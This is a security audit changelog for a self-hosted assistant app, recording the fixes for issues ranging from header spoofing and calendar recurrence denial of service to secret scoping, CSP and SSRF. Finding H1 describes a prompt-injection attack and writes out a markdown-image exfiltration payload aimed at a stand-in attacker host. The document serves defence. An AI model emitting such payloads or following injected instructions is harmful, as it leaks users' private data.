# Pre-release security audit, 2026-11-29

A read-only pre-release audit found 2 high, 5 medium, 8 low and 4 informational issues. All are fixed. This page records what changed and where.

Regression tests: `services/api/tests/test_security_audit_2026_11.py` (backend) and the smoke specs `scripts/smoke/specs/security-hardening.mjs` and `network-trust.mjs` (browser and network).

## High

| ID | Issue | Fix |
|---|---|---|
| H1 | A prompt-injected model reply or imported note could include `![x](https://attacker/?d=<data>)`; the browser loaded it on render, leaking private data without a click. | `apps/web/components/SafeMarkdown.tsx` renders every markdown image as a plain `[Image: …]` link (`rel="noopener noreferrer nofollow"`). Chat, Notes and Research all use it. CSP `img-src` is now `'self' data: blob:`. Never add `rehype-raw` or a custom `img` that loads remote URLs. |
| H2 | A 170-byte `FREQ=SECONDLY` calendar event took 53 s for a two-hour window and effectively forever for 30 days, in an uncancellable thread. | `calendar_sync._neutralise_dense_recurrences` drops sub-hourly RRULEs (SECONDLY, MINUTELY, more than one BYSECOND, more than 12 BYMINUTE values) and oversized RDATE lists. Expansion runs in a killable child process (`app/core/bounded.py`, `EXPANSION_TIMEOUT_SECONDS = 20`). |

## Medium

| ID | Issue | Fix |
|---|---|---|
| M1 | In `tailscale_serve` mode any client that reached `web:3000` (sibling containers, the host port) could send `Tailscale-User-Login` and be signed in; no login allowlist. | `apps/web/peer-address.cjs` (a `node --require` preload, also in `pnpm start`/`dev` and the Dockerfile) stamps the real TCP peer as `x-peer-address`, always overwriting a client copy. `lib/server-proxy.ts` forwards the Tailscale identity only when that peer is loopback (Tailscale Serve shares the web container's network namespace). The API requires `TAILSCALE_ALLOWED_USERS` and refuses everyone when it is empty. |
| M2 | In native mode every login appeared to come from the web container, so ten wrong passwords from anyone locked everyone out; the Cloudflare client address was trusted even without Cloudflare. | The web proxy sends the real peer (or, with `TRUST_FORWARDED_HEADERS=true`, the right-most `X-Forwarded-For` hop) as `X-Client-IP`. `X-Cf-Connecting-IP` is used only once the Access JWT verifies (`security.resolve_client_ip`, now async). Addresses with a past successful sign-in bypass the global ceiling but keep their own per-address limit. |
| M3 | The WhatsApp bridge held `INTERNAL_API_TOKEN`, which together with `X-Tailscale-Verified-User` is a full admin credential in Tailscale mode. | `/api/webhooks/whatsapp-bridge` is exempt from the internal token (`main.INTERNAL_TOKEN_EXEMPT_PATHS`; it is authenticated by `WHATSAPP_BRIDGE_TOKEN`). The bridge container and `index.js` no longer receive or send the internal token. |
| M4 | The web container mounted all of `data/config` (the master key, the bootstrap code) as the same uid and received `SECRET_KEY`. | The web container mounts only `data/config/themes`. `SECRET_KEY` is removed from the web service. The theme file lives at `data/config/themes/custom-themes.css`; `AppSettings.ensure_directories` moves an old `config/custom-themes.css` there once, and the web route still reads the old location for non-Docker installs. The entrypoint sets `config/` to 0700. |
| M5 | Each cloud call reserved a flat $0.02 while one chat turn could cost over $0.80, so concurrent requests could overshoot the daily limit several times over. | `LLMGateway.reserve_cloud_spend` holds the worst case for one model request (estimated input plus `WORST_CASE_OUTPUT_TOKENS`) and refuses when it would not fit. `_iteration_budget_ok` re-reserves before every further tool-loop request and research continuation, stopping with `BUDGET_STOP_TEXT` when the next one would not fit. Research jobs still polling a provider each hold `POLLING_RESEARCH_RESERVE_USD`. |

## Low

| ID | Fix |
|---|---|
| L1 | Every comparison of a client-supplied string uses `constant_time_str_equals`, so non-ASCII headers and usernames get 401 rather than 500. |
| L2 | `mask_secret_hint(value, key)`: passwords and shared secrets (`NO_CHARACTER_HINT_KEYS`) and anything shorter than 16 characters show no characters. URLs show scheme, host and port, with multi-segment paths masked. Hints are recomputed on read, so values stored by older versions are masked too. |
| L3 | With no `Origin` and no `Referer`, a mutation must carry `Sec-Fetch-Site: same-origin` whenever ambient credentials exist, which includes every non-native auth mode. The `/mcp` route honours `X-Forwarded-Host` only with `TRUST_FORWARDED_HEADERS=true`. |
| L4 | `refresh_external_mcp_tools` switches a tool off and back to needing approval when its description or schema changes. |
| L5 | Each endpoint has its own secret: `telegram_webhook_secret`, `briefing_webhook_secret`, `reminders_webhook_secret` and `paperless_webhook_secret`. `inbound_webhook_secret` is accepted only while the endpoint has no secret of its own. Telegram and the generic inbound hook authenticate before parsing the body. |
| L6 | Pages get a per-request nonce CSP from `apps/web/proxy.ts` (`'nonce-…' 'strict-dynamic'`, no `'unsafe-inline'` for scripts). The root layout is `force-dynamic` so Next.js can stamp the nonce. API routes and static files keep the fixed policy in `next.config.mjs`. |
| L7 | Cloudflare Access: one cached `PyJWKClient` per team, issuer checked (`https://<team domain>`), `exp`, `iss` and `aud` required, verification run off the event loop. |
| L8 | Watch-folder PDF extraction runs in one child process with a per-file timeout (`run_bounded_many`); a stuck file is skipped and a fresh child carries on. |

## Informational

| ID | Fix |
|---|---|
| I1 | `Permissions-Policy: geolocation=(self)`, so "Use this device's location" in Weather settings works. |
| I2 | `uv` is pinned in the API Dockerfile. tailscale, cloudflared, caddy and voice drop all capabilities (caddy keeps `NET_BIND_SERVICE`; tailscale runs in userspace mode), and their images can be pinned through `TAILSCALE_IMAGE`, `CLOUDFLARED_IMAGE`, `CADDY_IMAGE` and `VOICE_IMAGE`. The api container stays writable because its entrypoint creates the runtime user. |
| I3 | `ssrf.BLOCKED_INTERNAL_PORTS` (Docker Engine, Swarm, Kubernetes API, kubelet) are refused on local and private hosts, even allowlisted ones. |
| I4 | The full-text search sanitiser keeps Unicode word characters, so non-English searches work; tokens are still individually quoted. |

## Notes

- The optional containers' capability settings (`tailscale`, `cloudflared`, `caddy`, `voice`) and the narrower web mount were verified with `docker compose config`.
- `network-trust.mjs` binds a throwaway web server to all interfaces briefly during testing to verify non-loopback peer handling.
